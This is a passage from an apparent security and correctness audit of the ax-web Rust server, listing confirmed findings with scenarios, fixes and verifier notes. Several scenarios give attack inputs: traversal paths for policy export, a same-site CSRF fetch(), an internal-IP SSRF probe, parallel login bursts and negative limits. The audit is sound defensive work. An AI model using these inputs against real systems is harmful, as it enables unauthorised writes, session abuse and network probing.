- **Verifier:** mcp_trace.rs:30-59: when the served root has no verbose logs, pick_trace_project_root scans every path in load_workspace_config().recent and follows the one with the newest dated log. resolve_follow_root is called by all three handlers (/mcp-trace/path, /chunk, /events). The router is merged in savings.rs:99 and nested under /api/usage (workspace_state.rs:160). None of the handlers check hub.readonly or local_only. share_token_middleware (share_auth.rs:9-69) only checks the token and then passes the request on, so a share viewer reaches these routes. On a share server the hub is readonly, but recent projects still come from the owner's global workspace config, so the viewer is served another project's verbose log, and /chunk can page back through older days of it.

#### I039. Policy export writes to any path the client names

`crates/ax-web/src/policy.rs:1556` · important · security · effort S · **CONFIRMED**

- **Problem:** export_policy builds the target with project_root().join(&payload.out_dir). Path::join replaces the base when out_dir is absolute and does not stop `..`, so the export can be written anywhere the server user can write.
- **Scenario:** POST /api/policy/export with {"out_dir":"/Users/me/.config/x"} or "../../other-repo/.agents" writes rule and skill files outside the project. With web login enabled any member with a writable role can do this; without it, any local request can.
- **Fix:** Reject absolute paths and any `..` component. Canonicalize the parent and require it to stay under project_root before calling export_to_files.
- **Verifier:** export_policy (policy.rs:1548) checks readonly but then calls project_root().join(&payload.out_dir) without validating it. Path::join replaces the base when out_dir is absolute, and `..` is not normalized. export_policy_to_files_filtered (ax-policy/src/index.rs:294) calls create_dir_all and writes the rule and skill files under out_dir, with no containment check. The severity of important is reasonable, because the attack needs non-readonly access.

#### I040. Ship routes that write or call out are missing the read-only check

`crates/ax-web/src/ship.rs:244` · important · security · effort S · **CONFIRMED**

- **Problem:** In handle_ship_command the "evaluate" branch checks hub.readonly but the "draft" branch (244) does not and calls pipeline.create_draft_pr. handle_sonar_validate_login (394) takes an arbitrary host plus credentials from the body and makes the server call it, with no guard at all. handle_sonar_discover (366) calls daemon.spawn_sonar_auto_provision() from a GET even in read-only mode.
- **Scenario:** A read-only share viewer POSTs {"cmd":"draft","title":"x"} to /api/ship/command and a draft pull request is created from the owner's repository with the owner's git credentials. The same viewer uses /api/ship/sonar/validate-login with host=http://10.0.0.5:8080 to probe the owner's internal network.
- **Fix:** Add the readonly_err() check to the draft branch and to validate-login. Skip auto-provision when hub.readonly. Restrict validate-login to the configured Sonar host or its loopback candidates.
- **Verifier:** In handle_ship_command (ship.rs:207) only the "evaluate" branch checks hub.readonly. The "draft" branch calls pipeline.create_draft_pr with no check. handle_sonar_validate_login takes the host and credentials straight from the body and has no State and no guard. handle_sonar_discover is a GET that calls spawn_sonar_auto_provision when Sonar is enabled and reachable, with no readonly check. In a share session the share token is the only gate.

#### I041. Rate-limit check and increment are separate, so parallel requests bypass the 5-attempt limit

`crates/ax-web/src/web_auth.rs:624` · important · security · effort S · **CONFIRMED**

- **Problem:** The limit is read under the lock (lines 624-634), the lock is released, the slow Argon2 verification runs, and only then is the counter incremented (line 658). The same pattern is used in recover_login (897/931).
- **Scenario:** An attacker sends 200 login requests for the owner identity at once. All 200 read a count below 5 before any of them records a failure, so 200 password guesses are tested in one window instead of 5; repeating this every few seconds makes the limit ineffective.
- **Fix:** Reserve the attempt before verifying: increment under the lock first (reject when the count is already at the limit) and remove the entry on success.
- **Verifier:** web_auth.rs:623-634 reads the counter under the lock and drops it. The sqlx query at 635-645 then yields, so every concurrent task passes the check before any Argon2 verify (652-656) finishes and increments at 658-663. Nothing reserves an attempt atomically, so a parallel burst for one ip:identity key gets far more than 5 guesses per 300 s window.

#### I042. Origin check for mutations compares the Origin header with itself when AX_WEB_AUTH_ORIGIN is unset

`crates/ax-web/src/web_auth.rs:1367` · important · security · effort S · **CONFIRMED**

- **Problem:** gate() computes `expected = page_origin(req.headers())`. Without AX_WEB_AUTH_ORIGIN, page_origin (line 284) returns the request's own Origin header whenever it parses as an https (or http-loopback) origin. The following comparison `req_origin != expected` is then always false, so any https Origin is accepted. The only remaining CSRF defence is SameSite=Strict, which does not cover same-site origins (sibling subdomains, or another service on a different port of the same host).
- **Scenario:** ax is served at https://ax.corp.example without AX_WEB_AUTH_ORIGIN. A page on https://wiki.corp.example (same site) issues `fetch('https://ax.corp.example/api/memory/...', {method:'DELETE', credentials:'include'})`. The Strict cookie is sent, page_origin returns https://wiki.corp.example, the check passes and the mutation runs with the victim's session.
- **Fix:** Derive the expected origin only from trusted data: AX_WEB_AUTH_ORIGIN, or scheme + Host (with X-Forwarded-Proto) of the request, never from the Origin header. Keep the Origin-derived value only for the WebAuthn RP when nothing else is configured, and add a test for a foreign https Origin with a valid session.
- **Verifier:** Without AX_WEB_AUTH_ORIGIN, page_origin (lines 284-287) returns the request's own Origin whenever parse_origin accepts it (any https origin, or http loopback). gate() then compares req_origin with that same value (lines 1367-1378), so the check always passes for any https Origin. SameSite=Strict (line 238) still blocks cross-site requests but not same-site siblings such as another subdomain. The attack does require control of a same-site page, so the impact is conditional.

#### I043. Role gate leaves /api/agent (terminal, install, chat) open to non-admin and read-only members

`crates/ax-web/src/web_auth.rs:1389` · important · security · effort M · **CONFIRMED**

- **Problem:** The coarse role check is a deny-list (`admin_path`). `/api/agent/` is not on it, and the write check only applies to non-GET methods. `/api/agent/pty/ws` is a GET that upgrades to an interactive agent PTY on the host; agent_pty.rs checks only the Origin and `readonly` hub mode, not the member role. `/api/lsp`, `/api/neural`, `/api/specs`, `/api/dav/mount` are likewise not listed.
- **Scenario:** ax web bound to a LAN address with login enabled. A member with role `readonly` signs in at http://192.168.1.5:7070 and opens the terminal page: GET /api/agent/pty/ws passes the gate (GET, not an admin path) and the origin check (IP host, matching port), giving a read-only member an interactive agent CLI running as the server's OS user. A plain `member` can also POST /api/agent/install and /api/agent/chat/stream.
- **Fix:** Turn the gate into an allow-list: map each /api prefix to a required scope and default unknown prefixes to admin. At minimum add `/api/agent/` (and the other host-affecting prefixes) to the admin set and treat the WebSocket upgrade as a write.
- **Verifier:** admin_path (lines 1389-1397) does not list /api/agent/, and the write check (line 1401) applies only to non-GET methods. /api/agent/pty/ws is a GET route (agent.rs:647). handle_pty_ws (agent_pty.rs:29-52) checks only browser_origin_allowed, which accepts an IP-host Origin on the right port when the server is not local_only, and hub.readonly. It never checks the member role. MemberRole::Readonly exists (access_api.rs:178). A read-only member therefore gets a PTY. Members who have memory:write can POST /install and the chat routes.

#### I044. Workspace routes have no loopback Host/Origin guard (DNS rebinding) and /recent/add ignores read-only mode

`crates/ax-web/src/workspace.rs:609` · important · security · effort S · **CONFIRMED**

- **Problem:** Unlike agent install, vault folders, folder picker and remote-mcp (which call local_owner::browser_serves), the workspace router checks nothing about Host or Origin, and the server has no global Host validation. With login disabled (the default) the only protection is CORS, which DNS rebinding bypasses because the page becomes same-origin. handle_add_recent additionally has no `hub.readonly` check and writes the global config for any path string.
- **Scenario:** The user visits a malicious page that rebinds its hostname to 127.0.0.1:7070. The page calls GET /api/workspace/browse to enumerate directories anywhere on disk, POST /api/workspace/init/stream to run `ax init` in an arbitrary folder, POST /api/workspace/switch, and POST /api/workspace/purge with groups for a known project to delete its ax data.
- **Fix:** Add a router-level middleware that requires browser_serves(headers, hub.port) (loopback Host and matching Origin) for all /api/workspace routes, mirroring the vault-folders guard, and add the read-only check to /recent/add. Consider a global Host allow-list in serve_with.
- **Verifier:** router_hub (workspace.rs:609-621) has no browser_serves or Host check, unlike remote_mcp.rs:42, specs.rs:228 and access_api.rs:106. A grep finds no global Host-validation or rebinding middleware. The gate (web_auth.rs:1350-1352) passes every request through when login is disabled, and its Origin check runs only when login is active. handle_add_recent (440-447) takes no State and has no readonly check, so it writes the global recent list for any path.

#### I045. rename_stored deletes the destination first and copies rows without a transaction

`crates/ax-web/src/dav/fs.rs:966` · important · correctness · effort S · **CONFIRMED**

- **Problem:** The move deletes the whole destination tree, re-inserts each source row one by one under the new prefix, then deletes the source tree, all as separate statements on the pool. Nothing checks that `to` is not inside `from`. flush() on VaultFile also empties the buffer with mem::take, so a second flush would commit an empty file.
- **Scenario:** MOVE `/ax/attachments` to `/ax/attachments/old`: the rows are written under `attachments/old/...` and the final stored_delete_tree("attachments") removes them all, losing every attachment. Or the database returns busy halfway through a folder move: the destination's previous content is already deleted and only part of the source has been copied.
- **Fix:** Reject a destination equal to or below the source, and run the move in one transaction, ideally as a single `UPDATE dav_files SET path = ? || substr(path, ?) WHERE path = ? OR path LIKE ?` after deleting the destination inside the same transaction.
- **Verifier:** fs.rs:966-982: rename_stored runs stored_delete_tree(to), then one stored_put per row, then stored_delete_tree(from), as separate pool statements with no transaction. move_path (fs.rs:939-964) has no check that `to` is inside `from`. dav-server 0.11 handle_copymove only rejects path == dest (line 219). So MOVE a -> a/old writes rows under a/old/..., and the final DELETE ... LIKE 'a/%' removes them, losing the data. flush also uses mem::take (fs.rs:1094), so a second flush would commit an empty buffer.

#### I046. macOS mount point is ~/<name>, so the vault can be mounted over an existing home folder

`crates/ax-web/src/dav/mount.rs:303` · important · correctness · effort S · **CONFIRMED**

- **Problem:** mount_point_for builds `home().join(name)` and create_dir_all's it; valid_name accepts any 1-32 alphanumeric name, including Documents, Desktop, Downloads, Library or an existing project folder. mount_webdav then mounts on top of that directory.
- **Scenario:** The user (or a script calling `POST /api/dav/mount {"name":"Documents","autostart":true}`) names the vault 'Documents'. The WebDAV volume is mounted over ~/Documents, hiding all of the user's files, and the LaunchAgent re-mounts it at every login until the plist is removed by hand.
- **Fix:** Mount under a directory ax owns (for example ~/.ax/mnt/<name> or /Volumes via `mount_webdav` defaults) or refuse a mount point that already exists and is non-empty; keep the display name as the volume label only.
- **Verifier:** mount.rs:300-309: on macOS, mount_point_for is home().join(name) plus create_dir_all. valid_name (mount.rs:39-44) accepts names like 'Documents'. do_mount (mount.rs:399-430) runs /sbin/mount_webdav on that directory without checking that it is empty or is not a reserved folder, which hides the existing contents. One part is overstated: do_unmount removes the autostart file, so the plist does not have to be removed by hand.

#### I047. Skill enable and storage routes act on a rule when the names collide

`crates/ax-web/src/policy.rs:152` · important · correctness · effort S · **CONFIRMED**

- **Problem:** set_skill_enabled calls store.set_enabled(&name, ..) and set_skill_storage calls set_item_storage(&name, ..), the same untyped calls the rule routes use. PolicyStore::set_enabled (store.rs:732) looks up a rule with that id first and only then a skill. The review tests in this file confirm a rule and a skill may share an id.
- **Scenario:** A project has rule `subagents` and skill `subagents` (this repository does). PATCH /api/policy/skills/subagents/enabled {enabled:false} disables the rule and returns {ok:true,name:"subagents"}; the skill stays enabled.
- **Fix:** Give the store kind-specific methods (set_rule_enabled / set_skill_enabled, and the same for storage) and call the matching one from each route.
- **Verifier:** policy.rs:152 set_skill_enabled calls ws.policy.store.set_enabled(&name, ..). PolicyStore::set_enabled (store.rs:732-748) calls get_rule_doc(id_or_name) first and returns Ok(true) once it has saved the rule, so it never gets to the skill. set_item_storage (store.rs:606-612) also looks up the rule first. This project has both a rule `subagents` (.agents/rules/subagents.mdc) and a skill `subagents` (.agents/skills/subagents/SKILL.md), so PATCH /api/policy/skills/subagents/enabled changes the rule and still returns ok with the skill's name.

#### I048. Relocating policy to global is not atomic, hides errors and can panic

`crates/ax-web/src/policy.rs:859` · important · correctness · effort M · **CONFIRMED**

- **Problem:** relocate_policy checks existence with get_*_doc(..).ok().flatten().is_some(), then fetches the same document again and calls .unwrap() (859, 874). Database errors are turned into "not found". The copy is serialized with serde_json::to_value(&doc).unwrap_or(json!({})), written to global.db, and then the local item is deleted. In the "project" direction the global delete result is discarded (949).
- **Scenario:** A rule is deleted (file watcher, another tab, `ax sync`) between the two reads: the handler panics and the connection drops. If the local delete fails after the global upsert, the item exists in both places; if the global delete fails after the local save, the same happens in the other direction and the next relocate returns "already exists".
- **Fix:** Fetch the document once and match on it. Propagate store errors as 500. Fail if serialization fails instead of writing `{}`. Report a failed second step and roll back the first.
- **Verifier:** policy.rs:852-859 and 867-874 re-fetch the document with .ok().flatten().unwrap() after a separate existence check. If the document vanishes in between, or a DB error occurs, the handler panics. Errors in the existence check are turned into "not found". The global direction upserts to global.db (882-887) and then deletes locally (888-903) with no rollback, so a failed local delete leaves the item in both stores. The project direction saves locally and then discards the delete_policy_item result (949), giving the same duplicate. A later relocate back to the project then returns CONFLICT "already exists" (925). serde_json::to_value(&doc).unwrap_or(json!({})) is present at 861 and 876. The race window is narrow, but the code matches the claim.

#### I049. Raw user text goes into FTS5 MATCH, and limits are not clamped below zero

`crates/ax-web/src/queries.rs:478` · important · correctness · effort S · **CONFIRMED**

- **Problem:** get_nodes (478) and search (927) build the MATCH term as format!("{}*", q.trim()) with no quoting. FTS5 treats quotes, parentheses, `-`, `:`, AND/OR/NOT and `*` as syntax. In get_nodes the count query swallows the error with unwrap_or(0) (500, also 566, 880, 1066) while the row query returns it. The limit is bound as given; callers only apply .min(n), and SQLite reads a negative LIMIT as unlimited.
- **Scenario:** Searching for `foo(`, `a-b`, `C++` or `"x` returns HTTP 500 with an FTS syntax error instead of results. /api/search?q=a&limit=-1 returns every match because (-1).min(100) is -1.
- **Fix:** Quote the term as an FTS5 string (double the inner quotes, wrap in quotes, then append `*`). Return count errors instead of 0. Clamp limit and offset with .clamp(1, max) / .max(0) inside queries.rs.
- **Verifier:** get_nodes (queries.rs:478) and search (927) both bind format!("{}*", q.trim()) to `nodes_fts MATCH ?` with no FTS5 quoting, so input like `foo(` or `"x` is an FTS syntax error. In get_nodes the count query hides that error with unwrap_or(0) (500), while the row query propagates it with `?` (542), and handle_nodes turns it into api_err. Limits are clamped from above only: lib.rs:169 uses p.limit.min(2000) and lib.rs:252 uses p.limit.min(100), and limit is a plain i64. limit=-1 reaches `LIMIT ?`, which SQLite treats as no limit.

#### I050. Sonar scan and install write back a stale copy of the whole ship config

`crates/ax-web/src/ship.rs:672` · important · correctness · effort S · **CONFIRMED**

- **Problem:** handle_sonar_scan (661-672), sonar_scan_stream (713-723), handle_sonar_install (540-546) and sonar_operation_stream (790-803) read the full ShipConfig, run for minutes, then call daemon.set_config(config) with that old copy. The only field they changed is sonar.enabled (and podman_container). The result of set_config is also discarded with `let _ =`.
- **Scenario:** The user starts a full Sonar scan, then changes git roots or the review settings in Settings while it runs. When the scan finishes, set_config overwrites ship.toml with the pre-scan snapshot and the user's change is silently lost. If the write fails, the response still says ok.
- **Fix:** After the long operation, reload the current config and change only the field that needs changing, or add a daemon method that updates under its lock with a closure. Report set_config errors.
- **Verifier:** handle_sonar_install (540-546), handle_sonar_scan (661-672), sonar_scan_stream (713-723) and sonar_operation_stream Install (790-803) each take a snapshot with daemon.config().await, await a long install or scan, then call daemon.set_config(config) with that snapshot, and discard the result with `let _ =`. Other handlers that call set_config during that window (for example handle_sonar_exclude, 623-638) are overwritten: a classic lost update. Write failures are also hidden, so the response still reports ok:true.

#### I051. GET /api/specs imports plans into the database on every call, and read-type calls are blocked as writes

`crates/ax-web/src/specs.rs:258` · important · correctness · effort M · **CONFIRMED**

- **Problem:** list() calls ax_usage::import_workspace_plans (which scans the project, home and recent-project plan directories and stores what it finds) before every listing, and returns `specs: []` with an error when that fails. In read-only mode the graph pool is opened read_only (workspace_state.rs:224), so the import cannot write. Separately, write_hierarchy (59) refuses everything in read-only mode, including the read operations Tree, Provenance and Compare.
- **Scenario:** In an `ax share` session with the hierarchy flag off, the Specs page is empty with a SQLite read-only error as soon as there is a plan to import. With the flag on, POST /api/specs/tree returns {ok:false,error:"readonly"} so viewers cannot see the tree. In normal mode every page poll rescans plan directories on disk.
- **Fix:** Skip the import when hub.readonly and move it off the request path (startup plus a watcher or an explicit refresh). Split write_hierarchy so Tree, Provenance and Compare do not take the readonly branch.
- **Verifier:** specs.rs:258: list() calls ax_usage::import_workspace_plans on every GET when hierarchy is off, and returns `specs: []` with the error on failure. import_plan_dirs (spec_registry.rs:971) runs ensure_spec_schema, scans the plan dirs (up to 400 files) and stores them. In readonly mode workspace_state.rs:224 opens the graph pool with read_only(true), so the writes fail and the page is empty. write_hierarchy (specs.rs:59) returns "readonly" before dispatching any kind, including the pure reads Tree, Provenance and Compare (70, 71, 69).

#### I052. Purging the current project leaves the hub serving a closed pool while ax.db stays open

`crates/ax-web/src/workspace_state.rs:127` · important · correctness · effort M · **CONFIRMED**

- **Problem:** close_graph_pool_if_current closes only graph_pool and aborts only the sync task. The bundle stays installed in the hub, so every later `hub.read().await.graph_pool` query fails with PoolClosed. The separate policy pool (ax_policy::open_rw_pool on the same ax.db) and the watch/cleanup/dedup tasks stay alive, so the file is still open, contrary to the doc comment (on Windows the delete fails; on Unix a live inode remains). The read guard is also held across `graph_pool.close().await`, which waits for checked-out connections; a pending writer (switch) queued behind it blocks all new readers.
- **Scenario:** User purges the "database" group of the project that is currently open (workspace.rs:545). If deletion reports an error, or the user stays on the page, the graph, memory and search APIs all return errors until another workspace is selected; on Windows `.ax/ax.db` cannot be removed because the policy pool still holds it.
- **Fix:** Model this as a real state: take the write lock, replace the bundle with a closed/placeholder state (or switch to another project), then call the full WorkspaceBundle::close() including the policy pool before deleting files, and have handlers return a clear "no project open" error.
- **Verifier:** close_graph_pool_if_current (114-129) aborts only _sync_task and closes only graph_pool. The bundle stays installed, so later graph_pool users hit a closed pool. The policy pool from ax_policy::open_rw_pool on the same ax.db (239) and the watch, cleanup and dedup tasks stay alive, contrary to the doc comment at 112-113. handle_purge (workspace.rs:544-551) then deletes files without switching or reopening. The read guard is also held across graph_pool.close().await (116-127).

#### I053. Auth and external-agent child processes can hang forever and are never cancelled

`crates/ax-web/src/agent.rs:396` · important · reliability · effort M · **CONFIRMED**

- **Problem:** handle_auth_stream spawns the auth CLI with stdout and stderr piped, never reads either pipe, and blocks a spawn_blocking thread in child.wait() with no timeout. run_external_prompt (line 616) uses cmd.output() with no timeout and no kill_on_drop, inside a tokio::spawn that keeps running after the SSE client disconnects (send errors are ignored).
- **Scenario:** A login CLI prints more than the pipe buffer (64 KiB on macOS/Linux), or waits for input: the child blocks on write, wait() never returns, and one blocking-pool thread plus the child are leaked per click on 'Authenticate'. For chat, a user closes the tab while an agent run is stuck; the CLI keeps running (and spending tokens) with nobody reading the result, and repeated attempts pile up processes.
- **Fix:** Use tokio::process with Stdio::null() or stream the output lines to the SSE channel; wrap wait/output in tokio::time::timeout and kill the child on expiry; set kill_on_drop(true) and stop the task when tx.is_closed().
- **Verifier:** handle_auth_stream (agent.rs:393-401) pipes stdout and stderr, never reads them, and calls child.wait() with no timeout inside spawn_blocking (agent.rs:338). A child that fills the pipe buffer or waits for input blocks forever. run_external_prompt (agent.rs:603-626) calls tokio Command::output() with no timeout and no kill_on_drop. It runs inside tokio::spawn (agent.rs:489/510), so the run continues after the SSE client disconnects.

#### I054. PTY child process and two OS threads leak when the websocket closes

`crates/ax-web/src/agent_pty.rs:219` · important · reliability · effort S · **CONFIRMED**

- **Problem:** When the socket loop ends only the forward task is aborted. The child handle lives in a detached thread blocked in wait(), and the reader thread holds a clone of the master fd, so dropping `master`/`writer` does not close the PTY and the child receives no hang-up. Nothing ever calls kill. PTY writes (write_all/flush on a std Mutex) also run directly on the async task and block a runtime worker if the child stops reading.
- **Scenario:** A user opens the agent terminal, starts an interactive CLI and closes the browser tab (or the network drops). The CLI keeps running indefinitely with its reader and waiter threads; every reconnect starts another one. After a day of use several agent CLIs are alive in the background, each holding credentials and possibly a model session.
- **Fix:** Keep `child.clone_killer()` (portable_pty) before moving the child into the wait thread and call kill() after the receive loop exits; drop the master so the reader thread ends. Move PTY writes to a dedicated thread fed by a channel.
- **Verifier:** After the ws loop ends, only forward.abort() runs (agent_pty.rs:219). The child sits in a detached thread blocked in wait() (agent_pty.rs:149-150), and nothing calls kill. The reader thread owns a dup'd master fd from try_clone_reader (agent_pty.rs:278), so dropping writer and master does not hang up the PTY. The leak lasts until the child writes again: out_rx is dropped, the send fails, and the reader exits. An idle interactive CLI waiting for input stays alive indefinitely. PTY write_all/flush run on the async task under a std Mutex (agent_pty.rs:185-187, 207-209).

#### I055. Negative `limit` bypasses every page-size cap (SQLite LIMIT -1 means unlimited)

`crates/ax-web/src/lib.rs:169` · important · reliability · effort S · **CONFIRMED**

- **Problem:** handle_nodes, handle_files, handle_search and handle_unresolved clamp only the upper bound with `p.limit.min(max)` on an i64 taken from the query string, and queries.rs binds the value straight into `LIMIT ? OFFSET ?`. In the same file the graph handlers correctly use clamp(1, max). handle_source also computes `start + 200` and `end + context` on unchecked i64 values, which panics on overflow in debug builds.
- **Scenario:** `GET /api/nodes?limit=-1` (or /api/files, /api/search?q=a&limit=-1) returns every row: on a large monorepo that is hundreds of thousands of nodes serialised into one JSON response, which a share viewer can request repeatedly. `GET /api/source?path=x&start=9223372036854775807` overflows.
- **Fix:** Use `clamp(1, max)` for every limit and `max(0)` for offsets (ideally one shared helper or a validated extractor); use saturating_add in handle_source.
- **Verifier:** handle_nodes (lib.rs:169), handle_files (lib.rs:214), handle_search (lib.rs:252) and the handler at lib.rs:288 clamp only the upper bound with i64::min. queries.rs binds f.limit directly into LIMIT ? (queries.rs:541/592/892/1077, and search at 938), and SQLite treats a negative LIMIT as no limit. The graph handlers use clamp(1, max) (lib.rs:462/536). handle_source computes start + 200 and end + context on unchecked i64 values (lib.rs:413-416), which overflows for a start near i64::MAX: a panic in debug builds, wrap-around in release.

#### I056. Starting the web server force-kills whatever process is listening on the port

`crates/ax-web/src/lib.rs:945` · important · reliability · effort S · **CONFIRMED** (also reported in security)

- **Problem:** bind_web_listener calls free_web_port before even trying to bind, and again on AddrInUse. ax_utils::kill_listening_on_port force-kills every pid listening on that port except itself, without checking that it is an ax process and without asking.
- **Scenario:** A developer has another tool (a dev server, a database admin UI) on port 7070 and runs `ax web`. That unrelated process is killed immediately with a force kill and loses its in-memory state; the only trace is one stderr line.
- **Fix:** Try to bind first. On AddrInUse identify the owner: only stop it when it is an ax process (check the executable name or a pid file written by ax web), otherwise fail with a clear message suggesting `--port`. Prefer a graceful signal before a force kill.
- **Verifier:** bind_web_listener (lib.rs:929-930) calls free_web_port before trying to bind, and again on AddrInUse. free_web_port (lib.rs:945) calls ax_utils::kill_listening_on_port, which force-kills every pid lsof reports listening on the port except itself (ax-utils process.rs:16-27). It never checks the process identity or asks, and the only trace is an eprintln.

#### I057. Blocking process and file work runs on async workers, sometimes while holding the hub lock

`crates/ax-web/src/okf_api.rs:185` · important · reliability · effort M · **CONFIRMED**

- **Problem:** Several handlers do slow synchronous work directly in async fn: okf export/validate/publish (file tree writes and a git clone/commit/push in publish_okf_wiki), memory.rs handle_diff/handle_file_changes/handle_file_links (multiple std::process::Command git invocations, one per path, with the `ws` read guard held), agent.rs handle_install/handle_install_stream/handle_status (installer and CLI detection), domain_graph load/save. docs_catalog::handle_sync (docs_catalog.rs:45) holds the hub read guard across the whole network sync. None of these have timeouts.
- **Scenario:** The user clicks 'Publish to wiki' while the git remote is slow or prompting for credentials: a runtime worker is blocked for the duration, and with a few such calls the SSE feeds and API stall. During a docs-catalog sync a workspace switch requests the hub write lock; tokio's RwLock then queues all new readers behind it, so the whole Command Center freezes until the sync ends.
- **Fix:** Clone the root/pool out of the guard and drop it before slow work; move synchronous work into spawn_blocking or tokio::process with a timeout; batch the per-path git calls in handle_file_links.
- **Verifier:** okf_api.rs:185 calls the synchronous publish_okf_wiki directly in the async handler. In ax-core okf.rs:584-687 that function runs sync_wiki_repo plus `git add`, `git diff`, `git commit` and a push through std::process::Command, with no spawn_blocking and no timeout. (This handler drops the ws guard first, which fits 'sometimes'.) memory.rs runs several std::process::Command git calls (lines 464, 480, 596, 622, 648, 691) from handlers that hold `hub.read()` (for example handle_diff at line 506). docs_catalog.rs:45-56 takes `hub.read()` and holds it across `sync_catalog(...).await`. tokio's RwLock is fair, so a queued writer for a workspace switch blocks all new readers until that sync finishes. The mechanism and impact hold as described.

#### I058. A saved remote host cannot be removed once its port or credentials are unusable

`crates/ax-web/src/remote_host.rs:318` · important · reliability · effort S · **CONFIRMED**

- **Problem:** The port is picked once from the ephemeral range (247-251) and saved. probe() returns Err when something else answers on that port (131-141). change("remove") calls stop() first, which propagates that error, and credentials(root,false) fails when the keychain entry is gone. setup() refuses to run while the file exists (216). There is no path that only deletes the saved configuration.
- **Scenario:** After a reboot another program holds the saved port, or the OS keychain entry was removed. Start, stop and remove all return a 409 and setup says to remove the existing host first. The user has to delete .ax/command-center-remote-host.json by hand.
- **Fix:** In "remove", treat a foreign service on the port or missing credentials as "not our host" and continue with the cleanup. On start, pick a new port when the saved one is taken by another service.
- **Verifier:** change() (remote_host.rs:304-351) calls credentials(root,false) before matching the operation. With create=false a failed keychain load returns Err (lines 87-89). After that, 'remove' calls stop(), which calls probe() and passes its Err along when the port answers with a non-success status or a different publicUrl (131-141). Both happen before remove_file. scoped() runs first and can also fail. setup() refuses to run while the saved file exists (216-218). No route only deletes the saved config, so the user has to remove the file by hand.

#### I059. Replica setup holds the replication mutex and file lock for up to ten minutes

`crates/ax-web/src/replication_setup.rs:676` · important · reliability · effort M · **CONFIRMED**

- **Problem:** start() takes hub.replication.lock() at line 563 and the cross-process operation lock at 559, then awaits enroll (10 s timeout) and `ax server apply` with a 600 s timeout (676-688) and wait_ready, all while holding both. status() needs the same mutex (486).
- **Scenario:** The user connects a replica to a slow or large primary. For the whole apply the Settings status call hangs with no progress, stop/remove return "being changed by another Ax process", and a second click on Start queues behind the mutex and then runs a second setup.
- **Fix:** Do the enrollment and apply step outside the in-process mutex, keep only a short "setup in progress" state under it, and let status report that state. Reject a second start while one is running.
- **Verifier:** start() takes operation_lock (559) and then hub.replication.lock() (563), and holds both while it awaits enroll and then `ax server apply` under a 600 s tokio timeout (676-688), followed by the spawn. status() needs the same mutex at line 486, so it blocks for that whole time. One detail is wrong: a second Start click does not queue and run a second setup. It most likely fails at operation_lock with a CONFLICT, and if it did get through, running() would refuse it. The main claim, that status, stop and remove stall for up to ten minutes, holds.

#### I060. Argon2 hashing runs on the async runtime threads of an unauthenticated endpoint

`crates/ax-web/src/web_auth.rs:652` · important · reliability · effort S · **CONFIRMED**

- **Problem:** password_login verifies with Argon2 directly inside the async handler (also line 489 in setup and 716 in user_password). Argon2 default parameters take tens of milliseconds of CPU and ~19 MB per call, and the dummy hash is deliberately run for unknown identities. This blocks tokio worker threads.
- **Scenario:** A client sends a few dozen concurrent POST /api/web-auth/login requests with different identities (each gets its own rate-limit key). All worker threads are busy hashing; SSE streams, the terminal socket and every other API call stall until the burst ends.
- **Fix:** Run hashing and verification in tokio::task::spawn_blocking and bound concurrency with a small Semaphore so login bursts cannot starve the runtime.
- **Verifier:** Argon2::default().verify_password runs directly inside the async password_login handler (lines 652-656). The same applies to hash_password in setup (489) and user_password (716). The dummy hash also runs for unknown identities. There is no spawn_blocking anywhere in web_auth.rs. The rate-limit key is ip:hash(identity) (line 622), so concurrent requests with different identities all reach Argon2 and tie up the tokio worker threads.

#### I061. Login attempt map is never pruned and grows without bound

`crates/ax-web/src/web_auth.rs:659` · important · reliability · effort S · **CONFIRMED**

- **Problem:** login_attempts() is a process-global HashMap keyed by `ip:hash(identity)` (and `recovery:ip:hash(identity)`). Entries are removed only on a successful login for that exact key; failed attempts for other identities stay forever. The identity is attacker-chosen.
- **Scenario:** A script posts failed logins with a new random identity each time. Each request adds one permanent entry (about 100+ bytes); memory grows for the lifetime of the server. Behind a reverse proxy all clients share the peer IP 127.0.0.1, so an attacker can also keep the real owner's key at 5 failures and lock the owner out indefinitely.
- **Fix:** Evict entries older than the 300 s window on each insert (as store_challenge does), cap the map size, and add a per-IP limit that is independent of the identity. Behind a trusted local proxy, key on the forwarded client address.
- **Verifier:** login_attempts() is a process-global HashMap (lines 352-355). Entries are inserted on failure (line 659), reset in place after 300 seconds (lines 660-662), and removed only on a successful login for that exact key (line 666). Nothing prunes them, and the identity part of the key is attacker-chosen, so the map grows without bound. Behind a same-host proxy every client has peer IP 127.0.0.1, so repeated failures against a known Owner identity keep that key at the limit of 5 and lock the owner out.

#### I062. Workspace switch flag stays set forever when the request is cancelled

`crates/ax-web/src/workspace_state.rs:64` · important · reliability · effort S · **CONFIRMED**

- **Problem:** switch() sets `switching` to true, awaits a long async block, and resets the flag afterwards with a plain store. axum drops the handler future when the client disconnects, so the reset never runs. If the cancellation lands between `mem::replace` and `old.close()`, the old bundle's watch/sync/cleanup tasks are also never aborted (dropping a JoinHandle does not abort).
- **Scenario:** The user clicks a project in the switcher; WebHub::open of a large project takes several seconds (policy reindex, migrations). The user reloads the page. The future is dropped mid-await, `switching` remains true and every later switch returns "Workspace switch already in progress" until the server is restarted.
- **Fix:** Reset the flag from a Drop guard, and run the switch body in a spawned task (await its JoinHandle from the handler) so a client disconnect cannot interrupt it half-way.
- **Verifier:** workspace_state.rs:64 swaps `switching` to true and resets it only with a plain store at line 108, after the awaited block. There is no drop guard. handle_switch (workspace.rs:248) awaits hub.switch inline and does not spawn it, so dropping the handler future on client disconnect leaves the flag true for good. If that drop happens after mem::replace (83) but before old.close() (85), the old bundle's JoinHandles are dropped without abort() and its watch, sync, cleanup and dedup tasks keep running.

#### I063. Vault page lookups reload all memories / all global items per file, and listings do N+1 queries

`crates/ax-web/src/dav/fs.rs:383` · important · performance · effort M · **CONFIRMED**

- **Problem:** memory_for_stem loads up to 100,000 memory rows with bodies and recomputes all stems to resolve one file; it runs for every stat, open, save, rename and delete of a memory page. area_pages then does a linear `rows.iter().find` per stem (quadratic) and, for rules and skills, one get_*_doc plus one updated_at query per item. global_policy::leader (global_policy.rs:77) opens a new pool on global.db, loads the whole level and every payload, then picks one. links_api::entries repeats the same full loads on every /api/links call.
- **Scenario:** A project with 5,000 memories is opened as an Obsidian vault. Obsidian lists `memories/` and stats each file: 5,000 stats times 5,000 rows loaded is 25 million row materialisations, so the vault takes minutes to open and the server's memory spikes; the backlinks panel triggers the full load again per note.
